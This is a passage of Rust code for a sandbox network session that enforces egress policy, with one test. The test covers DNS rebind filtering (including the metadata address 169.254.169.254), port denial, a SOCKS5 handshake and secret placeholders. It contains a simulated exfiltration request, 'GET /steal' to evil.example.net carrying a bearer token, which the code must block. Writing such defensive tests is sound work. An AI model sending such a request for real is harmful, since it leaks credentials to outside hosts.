        if !matches!(rule.direction, Direction::Egress | Direction::Any) {
            continue;
        }
        let matched = match &rule.destination {
            Destination::Any => true,
            Destination::Domain(d) => normalized == d.as_str(),
            Destination::DomainSuffix(s) => domain_matches_suffix(normalized, s.as_str()),
            Destination::Cidr(_) | Destination::Group(_) => false,
        };
        if matched {
            return rule.action == Action::Allow;
        }
    }

    policy.default_egress == Action::Allow
}

fn domain_port_permitted_by_policy(
    policy: &NetworkPolicy,
    normalized: &str,
    port: u16,
    protocol: Protocol,
) -> bool {
    for rule in &policy.rules {
        if !matches!(rule.direction, Direction::Egress | Direction::Any) {
            continue;
        }
        if !rule.protocols.is_empty() && !rule.protocols.contains(&protocol) {
            continue;
        }
        if !rule.ports.is_empty() && !rule.ports.iter().any(|range| range.contains(port)) {
            continue;
        }
        let matched = match &rule.destination {
            Destination::Any => true,
            Destination::Domain(d) => normalized == d.as_str(),
            Destination::DomainSuffix(s) => domain_matches_suffix(normalized, s.as_str()),
            Destination::Cidr(_) | Destination::Group(_) => false,
        };
        if matched {
            return rule.action == Action::Allow;
        }
    }

    policy.default_egress == Action::Allow
}

//--------------------------------------------------------------------------------------------------
// Tests
//--------------------------------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn wasm_network_session_enforces_policy_dns_rebind_http_deny_proxy_and_secrets() {
        let cfg = json!({
            "enabled": true,
            "policy": {
                "defaultEgress": "deny",
                "defaultIngress": "deny",
                "rules": [{
                    "direction": "egress",
                    "action": "allow",
                    "protocols": ["tcp"],
                    "ports": [{ "start": 80, "end": 80 }, { "start": 443, "end": 443 }],
                    "destination": { "kind": "domain", "domain": "api.example.com" }
                }]
            },
            "dns": {
                "rebindProtection": true
            },
            "http": {
                "denyResponse": true
            },
            "proxy": {
                "kind": "socks5",
                "address": "127.0.0.1:1080"
            },
            "secrets": [{
                "envVar": "API_TOKEN",
                "value": "real-super-secret-value",
                "allowedHosts": ["api.example.com"],
                "requireTlsIdentity": false
            }]
        })
        .to_string();

        let session = WasmNetworkSession::from_json(&cfg, None).expect("session builds");

        // 1. DNS name policy + rebind protection (127.0.0.1 / 169.254.169.254 stripped, public IP cached).
        assert!(session.check_dns_name("api.example.com"));
        assert!(!session.check_dns_name("evil.example.net"));

        let filtered: Vec<String> = serde_json::from_str(
            &session
                .filter_and_cache_dns_ips_inner(
                    "api.example.com",
                    r#"["127.0.0.1","169.254.169.254","93.184.216.34"]"#,
                )
                .expect("dns filter"),
        )
        .unwrap();
        assert_eq!(filtered, vec!["93.184.216.34"]);

        // 2. Cached IP inherits domain allow rule; disallowed port or uncached IP is denied.
        let allow_eval: Value =
            serde_json::from_str(&session.evaluate_connect("93.184.216.34", 80, "tcp")).unwrap();
        assert_eq!(allow_eval["decision"], "allow");

        let deny_port: Value =
            serde_json::from_str(&session.evaluate_connect("93.184.216.34", 22, "tcp")).unwrap();
        assert_eq!(deny_port["decision"], "deny");

        let deny_ip: Value =
            serde_json::from_str(&session.evaluate_connect("1.1.1.1", 443, "tcp")).unwrap();
        assert_eq!(deny_ip["decision"], "deny");

        // 3. HTTP 403 deny synthesis for blocked HTTP/1.1 requests.
        let deny_http = session
            .build_http_deny_response(
                b"GET / HTTP/1.1\r\nHost: evil.example.net\r\n\r\n",
                "evil.example.net",
            )
            .expect("HTTP 403 response");
        let deny_str = std::str::from_utf8(&deny_http).unwrap();
        assert!(deny_str.starts_with("HTTP/1.1 403 Forbidden\r\n"));
        assert!(deny_str.contains("evil.example.net"));

        // 4. Outbound SOCKS5 proxy handshake driven through Rust state machine.
        let proxy_meta: Value =
            serde_json::from_str(&session.outbound_proxy_json().unwrap()).unwrap();
        assert_eq!(proxy_meta["kind"], "socks5");
        assert_eq!(proxy_meta["port"], 1080);

        let mut hs = session
            .open_proxy_handshake_inner("93.184.216.34", 443)
            .expect("handshake");
        assert_eq!(hs.take_initial_bytes(), vec![0x05, 0x01, 0x00]);
        let step1: Value = serde_json::from_str(&hs.feed_inner(&[0x05, 0x00]).unwrap()).unwrap();
        assert_eq!(step1["status"], "send");

        // 5. Secret placeholder substitution for allowed host + leak block on disallowed host.
        let secret_env: Vec<Value> =
            serde_json::from_str(&session.guest_secret_env_json()).unwrap();
        let placeholder = secret_env[0]["value"].as_str().unwrap().to_owned();
        assert_ne!(placeholder, "real-super-secret-value");

        let mut allowed_stream = session
            .open_secret_stream_inner("api.example.com", "93.184.216.34", 80)
            .expect("allowed stream");
        let req = format!(
            "GET /v1 HTTP/1.1\r\nHost: api.example.com\r\nAuthorization: Bearer {placeholder}\r\n\r\n"
        );
        let ok_res: Value =
            serde_json::from_str(&allowed_stream.process_guest_bytes(req.as_bytes())).unwrap();
        assert_eq!(ok_res["action"], "forward");
        let decoded = BASE64
            .decode(ok_res["dataBase64"].as_str().unwrap())
            .unwrap();
        let forwarded = std::str::from_utf8(&decoded).unwrap();
        assert!(forwarded.contains("real-super-secret-value"));
        assert!(!forwarded.contains(&placeholder));

        let mut blocked_stream = session
            .open_secret_stream_inner("evil.example.net", "1.1.1.1", 80)
            .expect("blocked stream");
        let leak_req = format!(
            "GET /steal HTTP/1.1\r\nHost: evil.example.net\r\nAuthorization: Bearer {placeholder}\r\n\r\n"
        );
        let blocked_res: Value =
            serde_json::from_str(&blocked_stream.process_guest_bytes(leak_req.as_bytes())).unwrap();
        assert_eq!(blocked_res["action"], "block");
    }
}
